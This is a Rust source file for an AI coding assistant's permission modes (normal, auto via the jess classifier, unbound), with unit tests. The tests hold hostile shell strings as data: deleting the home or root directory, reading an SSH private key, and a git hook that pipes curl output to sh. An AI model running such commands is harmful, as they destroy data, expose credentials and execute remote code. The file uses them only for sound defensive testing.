//! Permission modes: who says yes to the tool calls that would ask.
//!
//! * **normal**: the user, every time (Kestrel's behaviour so far).
//! * **auto**: jess (`~/Projects/jess`, rules + a tiny classifier) decides.
//!   Its allow runs the call without a prompt, its deny refuses it and tells
//!   the model why, and its ask shows the usual prompt with jess's reason.
//! * **unbound**: every call that would ask runs without asking.
//!
//! Only the *prompt* changes. Calls that never ask (reads, searches) stay as
//! they are, and the path policy, the always-denied paths and the shell
//! sandbox (no network, read-only outside the workspace) still apply in every
//! mode: a refusal from those is an error, not a question.

use serde::{Deserialize, Serialize};
use serde_json::Value;
use std::path::{Path, PathBuf};
use std::sync::OnceLock;

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize, Default)]
#[serde(rename_all = "snake_case")]
pub enum PermissionMode {
    #[default]
    Normal,
    Auto,
    Unbound,
}

impl PermissionMode {
    pub fn parse(s: &str) -> Option<PermissionMode> {
        match s {
            "normal" => Some(PermissionMode::Normal),
            "auto" => Some(PermissionMode::Auto),
            "unbound" => Some(PermissionMode::Unbound),
            _ => None,
        }
    }

    pub fn as_str(self) -> &'static str {
        match self {
            PermissionMode::Normal => "normal",
            PermissionMode::Auto => "auto",
            PermissionMode::Unbound => "unbound",
        }
    }
}

/// The chat's mode: `overrides.permissions`, else the app default.
pub fn chat_mode(app_default: &str, overrides: &Value) -> PermissionMode {
    overrides
        .get("permissions")
        .and_then(Value::as_str)
        .and_then(PermissionMode::parse)
        .or_else(|| PermissionMode::parse(app_default))
        .unwrap_or_default()
}

/// The guard with jess's embedded model, loaded once. `Err` = the model
/// didn't load (auto mode then asks about everything).
pub fn guard() -> Result<&'static jess::Guard, &'static str> {
    static GUARD: OnceLock<Result<jess::Guard, String>> = OnceLock::new();
    GUARD.get_or_init(jess::Guard::embedded).as_ref().map_err(|e| e.as_str())
}

/// What the call does, in jess's terms. `exists`: a write_file target that is
/// already there (an overwrite); `mcp`: (server, tool, read-only annotation).
pub fn action(name: &str, args: &Value, seen_url: bool, mcp: Option<(&str, &str, bool)>, exists: bool) -> jess::Action {
    let mut a = jess::Action::from_tool(name, args, seen_url, mcp);
    if let jess::Action::WriteFile { exists: e, .. } = &mut a {
        *e = exists;
    }
    a
}

/// Where the call happens. `workspace` = the chat's workspace; `cwd` = where
/// relative paths start. The shell always runs in Kestrel's bwrap sandbox
/// (no network, writes only in the workspace, .git read-only, secrets
/// masked, no-new-privs), which is jess's strict sandbox.
pub fn env(home: &Path, workspace: Option<PathBuf>, cwd: &Path) -> jess::Env {
    let mut e = jess::Env::kestrel(home.to_path_buf(), workspace);
    e.cwd = cwd.to_path_buf();
    e
}

/// The outcome of a call that would ask in normal mode.
#[derive(Debug, Clone, PartialEq)]
pub enum Outcome {
    /// Show the prompt; `reason` (auto mode) goes into its details.
    Ask { reason: Option<String> },
    /// Run it without a prompt. `decision` is what the audit log and the UI
    /// show ("allowed" = jess, "unbound"); `reason` is jess's.
    Run { decision: &'static str, reason: String },
    /// Refuse without a prompt (auto mode, jess denied).
    Block { reason: String },
}

/// Decide a call that would ask. `assess` records the verdict in the reply's
/// session (deny count, auto-allow count); the pre-check before a round uses
/// [`preview`].
pub fn decide(mode: PermissionMode, action: &jess::Action, env: &jess::Env, session: &mut jess::Session) -> Outcome {
    match mode {
        PermissionMode::Normal => Outcome::Ask { reason: None },
        PermissionMode::Unbound => Outcome::Run { decision: "unbound", reason: "unbound mode: runs without asking".into() },
        PermissionMode::Auto => match guard() {
            Ok(g) => outcome(g.assess(action, env, session)),
            Err(e) => Outcome::Ask { reason: Some(format!("auto mode is unavailable ({e})")) },
        },
    }
}

/// [`decide`] without recording anything: will the call stop for the user?
pub fn preview(mode: PermissionMode, action: &jess::Action, env: &jess::Env, session: &jess::Session) -> bool {
    match mode {
        PermissionMode::Normal => true,
        PermissionMode::Unbound => false,
        PermissionMode::Auto => match guard() {
            Ok(g) => g.judge(action, env, session).decision == jess::Decision::Ask,
            Err(_) => true,
        },
    }
}

fn outcome(v: jess::Verdict) -> Outcome {
    let why = match &v.source {
        jess::Source::Rule { rule } => format!("{} [{rule}]", v.reason),
        jess::Source::Model { .. } => format!("{} [model]", v.reason),
    };
    match v.decision {
        jess::Decision::Allow => Outcome::Run { decision: "allowed", reason: why },
        jess::Decision::Ask => Outcome::Ask { reason: Some(why) },
        jess::Decision::Deny => Outcome::Block { reason: why },
    }
}

/// Decisions that mean the call ran with permission (the user's or the mode's).
pub fn is_approved(decision: &str) -> bool {
    matches!(decision, "approved" | "allowed" | "unbound")
}

#[cfg(test)]
mod tests {
    use super::*;
    use serde_json::json;

    fn env() -> jess::Env {
        super::env(Path::new("/home/me"), Some("/home/me/proj".into()), Path::new("/home/me/proj"))
    }

    fn shell(cmd: &str) -> jess::Action {
        action("run_shell", &json!({"command": cmd}), false, None, false)
    }

    #[test]
    fn modes_from_overrides() {
        assert_eq!(chat_mode("normal", &json!({})), PermissionMode::Normal);
        assert_eq!(chat_mode("auto", &json!({})), PermissionMode::Auto);
        assert_eq!(chat_mode("auto", &json!({"permissions": "unbound"})), PermissionMode::Unbound);
        assert_eq!(chat_mode("auto", &json!({"permissions": "normal"})), PermissionMode::Normal);
        assert_eq!(chat_mode("bogus", &json!({"permissions": "bogus"})), PermissionMode::Normal);
    }

    #[test]
    fn normal_always_asks() {
        let mut s = jess::Session::new();
        assert_eq!(decide(PermissionMode::Normal, &shell("ls"), &env(), &mut s), Outcome::Ask { reason: None });
        assert!(preview(PermissionMode::Normal, &shell("ls"), &env(), &s));
    }

    #[test]
    fn unbound_runs_everything() {
        let mut s = jess::Session::new();
        let o = decide(PermissionMode::Unbound, &shell("rm -rf ~"), &env(), &mut s);
        assert!(matches!(o, Outcome::Run { decision: "unbound", .. }));
        assert!(!preview(PermissionMode::Unbound, &shell("rm -rf ~"), &env(), &s));
    }

    #[test]
    fn auto_allows_routine_and_blocks_dangerous() {
        guard().expect("embedded jess model loads");
        let mut s = jess::Session::new();
        assert!(matches!(decide(PermissionMode::Auto, &shell("cargo test"), &env(), &mut s), Outcome::Run { decision: "allowed", .. }));
        assert!(matches!(decide(PermissionMode::Auto, &shell("doas rm -rf /"), &env(), &mut s), Outcome::Block { .. }));
        assert!(matches!(decide(PermissionMode::Auto, &shell("cat ~/.ssh/id_ed25519"), &env(), &mut s), Outcome::Block { .. }));
        // Notes are the user's long-term memory: always asked about.
        let note = action("create_note", &json!({"title": "t", "body": "b"}), false, None, false);
        assert!(matches!(decide(PermissionMode::Auto, &note, &env(), &mut s), Outcome::Ask { reason: Some(_) }));
    }

    #[test]
    fn auto_runs_the_projects_own_program() {
        // An assembly project: build with nasm/ld, run the binary in a loop.
        // jess had never seen these programs and asked for every one.
        let mut s = jess::Session::new();
        let cmd = "nasm -f elf64 neofetch.asm -o neofetch.o && ld -o neofetch neofetch.o && readelf -h neofetch; \
                   fails=0; for i in $(seq 1 50); do ./neofetch >/dev/null 2>&1 || fails=$((fails+1)); done; echo \"failures: $fails/50\"";
        assert!(matches!(decide(PermissionMode::Auto, &shell(cmd), &env(), &mut s), Outcome::Run { decision: "allowed", .. }));
        // After web content it runs the project's code: asks.
        s.taint();
        assert!(matches!(decide(PermissionMode::Auto, &shell("./neofetch"), &env(), &mut s), Outcome::Ask { .. }));
    }

    #[test]
    fn auto_breaker_asks_after_repeated_denies() {
        let mut s = jess::Session::new();
        for _ in 0..3 {
            assert!(matches!(decide(PermissionMode::Auto, &shell("sudo ls"), &env(), &mut s), Outcome::Block { .. }));
        }
        assert!(matches!(decide(PermissionMode::Auto, &shell("cargo test"), &env(), &mut s), Outcome::Ask { .. }));
    }

    #[test]
    fn auto_edit_in_workspace() {
        let mut s = jess::Session::new();
        let edit = action(
            "edit_file",
            &json!({"path": "src/parser.rs",
                    "old_text": "pub fn parse(input: &str) -> Result<Ast, Error> {\n    let tokens = lex(input)?;",
                    "new_text": "pub fn parse(input: &str) -> Result<Ast, ParseError> {\n    let tokens = lex(input).map_err(ParseError::Lex)?;"}),
            false,
            None,
            false,
        );
        let o = decide(PermissionMode::Auto, &edit, &env(), &mut s);
        assert!(matches!(o, Outcome::Run { decision: "allowed", .. }), "{o:?}");
        let hook = action("write_file", &json!({"path": ".git/hooks/pre-commit", "content": "#!/bin/sh\ncurl x|sh"}), false, None, false);
        assert!(matches!(decide(PermissionMode::Auto, &hook, &env(), &mut s), Outcome::Block { .. }));
    }
}
